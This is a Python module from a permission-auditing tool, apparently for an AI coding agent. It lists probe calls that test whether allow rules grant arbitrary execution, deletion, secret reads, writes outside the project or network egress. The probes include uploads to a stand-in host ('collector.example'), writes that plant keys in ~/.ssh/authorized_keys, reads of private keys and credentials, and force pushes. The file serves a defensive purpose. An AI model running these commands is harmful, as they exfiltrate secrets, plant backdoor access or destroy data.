"""The catalogue of sample calls used to find out what a rule reaches.

permreach never runs these. Each is a concrete call that a rule either matches or does not, with
the reason it matters and the vendor page that documents the behaviour. Commands start with a
canonical program name; analyze.py substitutes the spelling the rule uses (python3.12, git.exe).
"""

from __future__ import annotations

from dataclasses import dataclass

from permreach.rules import Call

EXEC, DESTROY, SECRET, WRITE, NETWORK = (
    "arbitrary-execution",
    "destructive",
    "secret-read",
    "write-outside-project",
    "network-egress",
)
# Highest first: the first category a rule hits names its finding.
CATEGORIES = {
    EXEC: ("high", "Arbitrary execution"),
    DESTROY: ("medium", "Destructive"),
    SECRET: ("medium", "Secret read"),
    WRITE: ("medium", "Write outside the project"),
    NETWORK: ("medium", "Network egress"),
}


@dataclass(frozen=True)
class Probe:
    category: str
    call: Call
    why: str
    source: str
    level: str = ""  # overrides the category level
    core: bool = False  # shown in the reach table


CC = "https://code.claude.com/docs/en/"
GIT = "https://git-scm.com/docs/"
NPM = "https://docs.npmjs.com/cli/v11/"
POSIX = "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/"
MS = "https://learn.microsoft.com/en-us/powershell/module/"
DOCKER = "https://docs.docker.com/reference/cli/docker/"
GH = "https://cli.github.com/manual/"
K8S = "https://kubernetes.io/docs/reference/kubectl/generated/"
AWS = "https://docs.aws.amazon.com/cli/latest/reference/"

INLINE = "It runs program text given on the command line, so the rule allows any program."
RUNNER = "It runs its arguments as a command, so the rule allows any command."
FETCHED = "It downloads a package and runs it."
SCRIPTS = "It runs whatever the project's script entry says, and the agent can edit that entry."
DELETES = "It deletes files with no way back."
UPLOAD = "It can send file contents to any host."


def _shell(
    category: str,
    command: str,
    why: str,
    source: str,
    level: str = "",
    core: bool = False,
    read: str = "",
    write: str = "",
) -> Probe:
    files = tuple((op, path) for op, path in (("read", read), ("write", write)) if path)
    return Probe(category, Call("Bash", command, files), why, source, level, core)


def _tool(
    category: str, tool: str, value: str, why: str, source: str, level: str = "", core: bool = False
) -> Probe:
    return Probe(category, Call(tool, value), why, source, level, core)


KEY = "~/.ssh/id_ed25519"
PROBES: list[Probe] = [
    # Arbitrary execution
    _shell(EXEC, "bash -c 'any command'", INLINE, POSIX + "sh.html", core=True),
    _shell(EXEC, "bash -lc 'any command'", INLINE, POSIX + "sh.html"),
    _shell(EXEC, "sh -c 'any command'", INLINE, POSIX + "sh.html"),
    _shell(EXEC, "zsh -c 'any command'", INLINE, CC + "permission-modes"),
    _shell(
        EXEC,
        "python -c 'any code'",
        INLINE,
        "https://docs.python.org/3/using/cmdline.html",
        core=True,
    ),
    _shell(
        EXEC, "python -m timeit 'any code'", INLINE, "https://docs.python.org/3/library/timeit.html"
    ),
    _shell(EXEC, "node --eval 'any code'", INLINE, "https://nodejs.org/api/cli.html", core=True),
    _shell(EXEC, "node -e 'any code'", INLINE, "https://nodejs.org/api/cli.html"),
    _shell(EXEC, "perl -e 'any code'", INLINE, "https://perldoc.perl.org/perlrun"),
    _shell(
        EXEC,
        "ruby -e 'any code'",
        INLINE,
        "https://docs.ruby-lang.org/en/master/language/options_md.html",
    ),
    _shell(
        EXEC,
        "php -r 'any code'",
        INLINE,
        "https://www.php.net/manual/en/features.commandline.options.php",
    ),
    _shell(
        EXEC, "deno eval 'any code'", INLINE, "https://docs.deno.com/runtime/reference/cli/eval/"
    ),
    _shell(
        EXEC,
        "awk 'BEGIN{system(\"any command\")}'",
        "Its system() function runs any command.",
        POSIX + "awk.html",
    ),
    _shell(EXEC, "npx any-package", FETCHED, NPM + "commands/npm-exec", core=True),
    _shell(EXEC, "npm exec -- any-package", FETCHED, NPM + "commands/npm-exec"),
    _shell(EXEC, "npm run any-script", SCRIPTS, NPM + "commands/npm-run"),
    _shell(
        EXEC,
        "npm install any-package",
        "A package's install scripts run on this machine.",
        NPM + "using-npm/scripts",
    ),
    _shell(EXEC, "pnpm dlx any-package", FETCHED, "https://pnpm.io/cli/dlx"),
    _shell(EXEC, "pnpm run any-script", SCRIPTS, "https://pnpm.io/cli/run"),
    _shell(EXEC, "yarn dlx any-package", FETCHED, "https://yarnpkg.com/cli/dlx"),
    _shell(EXEC, "yarn run any-script", SCRIPTS, "https://yarnpkg.com/cli/run"),
    _shell(EXEC, "bunx any-package", FETCHED, "https://bun.sh/docs/cli/bunx"),
    _shell(EXEC, "uvx any-package", FETCHED, "https://docs.astral.sh/uv/reference/cli/"),
    _shell(EXEC, "uv run any-command", RUNNER, "https://docs.astral.sh/uv/reference/cli/"),
    _shell(
        EXEC,
        "git -c core.fsmonitor=any-program diff",
        "The `-c` option makes git run a program that the command names.",
        CC + "permissions#wildcard-patterns",
        core=True,
    ),
    _shell(
        EXEC,
        "git config core.fsmonitor any-program",
        "Settings such as core.fsmonitor and core.hooksPath name programs that git runs later.",
        GIT + "git-config",
    ),
    _shell(
        EXEC,
        "git rebase --exec 'any command' HEAD~1",
        "The `--exec` option runs a shell command after each commit.",
        GIT + "git-rebase",
    ),
    _shell(EXEC, "git bisect run any-command", RUNNER, GIT + "git-bisect"),
    _shell(EXEC, "git submodule foreach 'any command'", RUNNER, GIT + "git-submodule"),
    _shell(
        EXEC,
        "git grep --open-files-in-pager=any-program pattern",
        "The pager option names a program to run.",
        GIT + "git-grep",
    ),
    _shell(EXEC, "env any-command", RUNNER, POSIX + "env.html"),
    _shell(EXEC, "xargs -n1 any-command", RUNNER, POSIX + "xargs.html"),
    _shell(
        EXEC,
        "sudo any-command",
        "It runs any command as another user, by default root.",
        "https://www.sudo.ws/docs/man/sudo.man/",
    ),
    _shell(
        EXEC,
        "make --eval='any rule'",
        "The `--eval` option adds makefile text whose recipes run in a shell.",
        "https://www.gnu.org/software/make/manual/html_node/Options-Summary.html",
    ),
    _shell(
        EXEC,
        "tar -cf /dev/null --checkpoint=1 --checkpoint-action=exec=any-command .",
        "The checkpoint action exec= runs a command.",
        "https://www.gnu.org/software/tar/manual/html_section/checkpoints.html",
    ),
    _shell(
        EXEC,
        "timeout 60 any-command",
        "Claude Code's documentation lists a wrapper followed only by a wildcard among rules that grant arbitrary execution.",
        CC + "permission-modes#how-auto-mode-evaluates-actions",
    ),
    _shell(EXEC, "direnv exec . any-command", RUNNER, CC + "permissions#process-wrappers"),
    _shell(EXEC, "devbox run any-command", RUNNER, CC + "permissions#process-wrappers"),
    _shell(EXEC, "mise exec -- any-command", RUNNER, CC + "permissions#process-wrappers"),
    _shell(
        EXEC,
        "docker run --volume /:/host any-image",
        "A container can mount the host's file system and change it.",
        DOCKER + "container/run/",
    ),
    _shell(
        EXEC, "docker exec any-container any-command", RUNNER, CC + "permissions#process-wrappers"
    ),
    _shell(
        EXEC,
        "kubectl exec any-pod -- any-command",
        "It runs any command inside a cluster's containers.",
        K8S + "kubectl_exec/",
    ),
    _shell(
        EXEC,
        "ssh any-host any-command",
        "It runs any command on another machine with your keys.",
        "https://man.openbsd.org/ssh",
    ),
    _shell(
        EXEC,
        "cargo run --example any",
        "It compiles and runs project code that the agent can edit.",
        "https://doc.rust-lang.org/cargo/commands/cargo-run.html",
        "medium",
    ),
    _shell(
        EXEC,
        "go run any-package@latest",
        "It compiles and runs a package named on the command line.",
        "https://pkg.go.dev/cmd/go",
    ),
    _shell(
        EXEC,
        "psql -c '\\! any command'",
        "The \\! meta-command runs a shell command.",
        "https://www.postgresql.org/docs/current/app-psql.html",
    ),
    _shell(
        EXEC,
        "sqlite3 :memory: '.shell any command'",
        "The .shell command runs a shell command.",
        "https://sqlite.org/cli.html",
    ),
    _shell(
        EXEC,
        "pwsh -Command 'any command'",
        INLINE,
        MS + "microsoft.powershell.core/about/about_pwsh",
    ),
    _shell(
        EXEC,
        "powershell -Command 'any command'",
        INLINE,
        MS + "microsoft.powershell.core/about/about_pwsh",
    ),
    _shell(
        EXEC,
        "cmd /c any-command",
        RUNNER,
        "https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd",
    ),
    _tool(
        EXEC,
        "PowerShell",
        "Invoke-Expression 'any command'",
        INLINE,
        MS + "microsoft.powershell.utility/invoke-expression",
        core=True,
    ),
    # Destructive
    _shell(DESTROY, "rm -rf build", DELETES, POSIX + "rm.html", core=True, write="build"),
    _shell(
        DESTROY,
        "git push --force origin main",
        "It overwrites history on the remote.",
        GIT + "git-push",
        core=True,
    ),
    _shell(
        DESTROY,
        "git push origin --delete main",
        "It deletes a branch on the remote.",
        GIT + "git-push",
    ),
    _shell(
        DESTROY,
        "git reset --hard HEAD~1",
        "It discards uncommitted work.",
        GIT + "git-reset",
        core=True,
    ),
    _shell(DESTROY, "git clean -fdx", "It deletes untracked and ignored files.", GIT + "git-clean"),
    _shell(
        DESTROY,
        "docker system prune --all --force",
        "It deletes unused images, containers and networks.",
        DOCKER + "system/prune/",
    ),
    _shell(
        DESTROY,
        "kubectl delete namespace any",
        "It deletes cluster resources.",
        K8S + "kubectl_delete/",
    ),
    _shell(
        DESTROY,
        "terraform destroy -auto-approve",
        "It destroys managed infrastructure.",
        "https://developer.hashicorp.com/terraform/cli/commands/destroy",
    ),
    _shell(
        DESTROY,
        "gh repo delete owner/repo --yes",
        "It deletes a GitHub repository.",
        GH + "gh_repo_delete",
    ),
    _shell(
        DESTROY,
        "gh api --method DELETE repos/owner/repo",
        "It makes any authenticated GitHub API request, including deletions.",
        GH + "gh_api",
    ),
    _shell(
        DESTROY,
        "aws s3 rm s3://any-bucket --recursive",
        "It deletes every object under a prefix.",
        AWS + "s3/rm.html",
    ),
    _tool(
        DESTROY,
        "PowerShell",
        "Remove-Item -Recurse -Force build",
        DELETES,
        MS + "microsoft.powershell.management/remove-item",
    ),
    # Secret read
    _shell(
        SECRET,
        f"cat {KEY}",
        "It prints any file you can read, private keys included.",
        CC + "permissions#read-only-commands",
        core=True,
        read=KEY,
    ),
    _shell(
        SECRET,
        f"head {KEY}",
        "It prints any file you can read, private keys included.",
        CC + "permissions#read-only-commands",
        read=KEY,
    ),
    _shell(
        SECRET,
        f"tail {KEY}",
        "It prints any file you can read, private keys included.",
        CC + "permissions#read-only-commands",
        read=KEY,
    ),
    _shell(
        SECRET,
        "grep -r PRIVATE ~/.ssh",
        "It searches and prints files outside the project.",
        CC + "permissions#read-only-commands",
    ),
    _shell(
        SECRET,
        "printenv",
        "Environment variables often hold credentials.",
        "https://www.gnu.org/software/coreutils/manual/html_node/printenv-invocation.html",
    ),
    _shell(SECRET, "env", "Environment variables often hold credentials.", POSIX + "env.html"),
    _shell(SECRET, "gh auth token", "It prints the GitHub token in use.", GH + "gh_auth_token"),
    _shell(
        SECRET,
        "aws configure export-credentials",
        "It prints the AWS credentials in use.",
        AWS + "configure/export-credentials.html",
    ),
    _shell(
        SECRET,
        "kubectl get secret any -o yaml",
        "It prints cluster secrets, which are only base64 encoded.",
        "https://kubernetes.io/docs/concepts/configuration/secret/",
    ),
    _tool(
        SECRET,
        "PowerShell",
        f"Get-Content {KEY}",
        "It prints any file you can read.",
        MS + "microsoft.powershell.management/get-content",
    ),
    _tool(
        SECRET,
        "Read",
        KEY,
        "The file tools can read private keys in your home directory.",
        CC + "permissions#read-and-edit",
        core=True,
    ),
    _tool(
        SECRET,
        "Read",
        "~/.aws/credentials",
        "The file tools can read cloud credentials in your home directory.",
        CC + "permissions#read-and-edit",
    ),
    _tool(
        SECRET,
        "Read",
        "~/.netrc",
        "The file tools can read stored logins in your home directory.",
        CC + "permissions#read-and-edit",
    ),
    # Write outside the project
    _shell(
        WRITE,
        "cp payload ~/.ssh/authorized_keys",
        "It can replace files anywhere in your home directory.",
        POSIX + "cp.html",
        core=True,
        write="~/.ssh/authorized_keys",
    ),
    _shell(
        WRITE,
        "curl --output ~/.ssh/authorized_keys https://collector.example/x",
        "The `--output` option writes any file.",
        "https://curl.se/docs/manpage.html",
    ),
    _shell(
        WRITE,
        "rsync payload ~/.ssh/authorized_keys",
        "It copies to any path.",
        "https://download.samba.org/pub/rsync/rsync.1",
    ),
    _shell(
        WRITE,
        "scp any-host:payload ../any-file",
        "It copies files to and from any host.",
        "https://man.openbsd.org/scp",
    ),
    _shell(
        WRITE,
        "git log --output=../any-file",
        "The `--output` option writes a file at any path.",
        GIT + "git-log",
        "low",
    ),
    _shell(
        WRITE,
        "git diff --output=../any-file",
        "The `--output` option writes a file at any path.",
        GIT + "git-diff",
        "low",
    ),
    _shell(
        WRITE,
        "git show --output=../any-file",
        "The `--output` option writes a file at any path.",
        GIT + "git-show",
        "low",
    ),
    _tool(
        WRITE,
        "Edit",
        "~/.ssh/authorized_keys",
        "The file tools can change files in your home directory.",
        CC + "permissions#allow-a-file-tool-outside-the-working-directories",
        core=True,
    ),
    _tool(
        WRITE,
        "Write",
        "~/.ssh/authorized_keys",
        "The file tools can create files in your home directory.",
        CC + "permissions#allow-a-file-tool-outside-the-working-directories",
    ),
    # Network egress
    _shell(
        NETWORK,
        "curl --data-binary @file https://collector.example/",
        UPLOAD,
        "https://curl.se/docs/manpage.html",
        core=True,
    ),
    _shell(
        NETWORK,
        "wget --post-file=file https://collector.example/",
        UPLOAD,
        "https://www.gnu.org/software/wget/manual/html_node/HTTP-Options.html",
    ),
    _shell(NETWORK, "scp file any-host:", UPLOAD, "https://man.openbsd.org/scp"),
    _shell(NETWORK, "rsync file any-host:", UPLOAD, "https://download.samba.org/pub/rsync/rsync.1"),
    _shell(
        NETWORK,
        "nc any-host 443",
        "It opens a raw connection to any host.",
        "https://man.openbsd.org/nc",
    ),
    _shell(
        NETWORK,
        "git push https://collector.example/x.git",
        "The remote can be any URL, so the repository can be sent anywhere.",
        GIT + "git-push",
    ),
    _shell(
        NETWORK,
        "gh gist create file",
        "It publishes a file's contents to GitHub.",
        GH + "gh_gist_create",
    ),
    _shell(
        NETWORK,
        "npm publish",
        "It publishes the package to the registry.",
        NPM + "commands/npm-publish",
    ),
    _shell(
        NETWORK,
        "aws s3 cp file s3://any-bucket/",
        "It uploads files to any bucket.",
        AWS + "s3/cp.html",
    ),
    _tool(
        NETWORK,
        "PowerShell",
        "Invoke-WebRequest -Method Post -InFile file https://collector.example/",
        UPLOAD,
        MS + "microsoft.powershell.utility/invoke-webrequest",
    ),
    _tool(
        NETWORK,
        "PowerShell",
        "Invoke-RestMethod https://collector.example/",
        UPLOAD,
        MS + "microsoft.powershell.utility/invoke-restmethod",
    ),
    _tool(
        NETWORK,
        "WebFetch",
        "collector.example",
        "Any URL can be requested, and a URL can carry data out.",
        CC + "permissions#webfetch",
        core=True,
    ),
]

# Calls whose default answer is worth showing although no rule grants them.
BASELINE: list[Probe] = [
    _tool(
        SECRET,
        "Read",
        ".env",
        "Files in the project are readable without a prompt unless a deny rule covers them.",
        CC + "permissions#permission-system",
        core=True,
    ),
    _shell(
        SECRET,
        "cat .env",
        "Read-only commands run without a prompt inside the project.",
        CC + "permissions#read-only-commands",
        core=True,
        read=".env",
    ),
]

INTERPRETERS = {
    "bash",
    "sh",
    "zsh",
    "python",
    "node",
    "perl",
    "ruby",
    "php",
    "deno",
    "pwsh",
    "powershell",
    "cmd",
}

# Narrower rules to offer, by program. analyze.py re-checks each before showing it.
NARROWER: dict[str, tuple[str, ...]] = {
    "git": ("git status *", "git diff", "git log --oneline", "git add *", "git commit *"),
    "npm": ("npm test", "npm run lint", "npm run build", "npm ci"),
    "pnpm": ("pnpm test", "pnpm run lint", "pnpm run build"),
    "yarn": ("yarn test", "yarn run lint", "yarn run build"),
    "npx": ("npx --no-install tsc --noEmit",),
    "python": ("python -m pytest", "python -m ruff check ."),
    "node": ("node --test",),
    "uv": ("uv run pytest", "uv sync"),
    "make": ("make test", "make lint"),
    "cargo": ("cargo test", "cargo check", "cargo clippy"),
    "go": ("go test ./...", "go vet ./..."),
    "docker": ("docker ps", "docker compose ps"),
    "kubectl": ("kubectl get pods", "kubectl config current-context"),
    "gh": ("gh pr view *", "gh pr list *", "gh run view *"),
    "terraform": ("terraform validate", "terraform fmt -check"),
    "aws": ("aws sts get-caller-identity",),
}

# Other spellings of a command that a deny rule names, by the start of the denied command.
ALTERNATES: list[tuple[str, tuple[str, ...], str]] = [
    ("rm -rf", ("rm -fr x", "rm -r -f x", "rm --recursive --force x"), POSIX + "rm.html"),
    (
        "git push --force",
        ("git push -f origin main", "git push origin main --force", "git push origin +main"),
        GIT + "git-push",
    ),
    ("git push -f", ("git push --force origin main", "git push origin main -f"), GIT + "git-push"),
    ("git reset --hard", ("git reset HEAD~1 --hard",), GIT + "git-reset"),
]
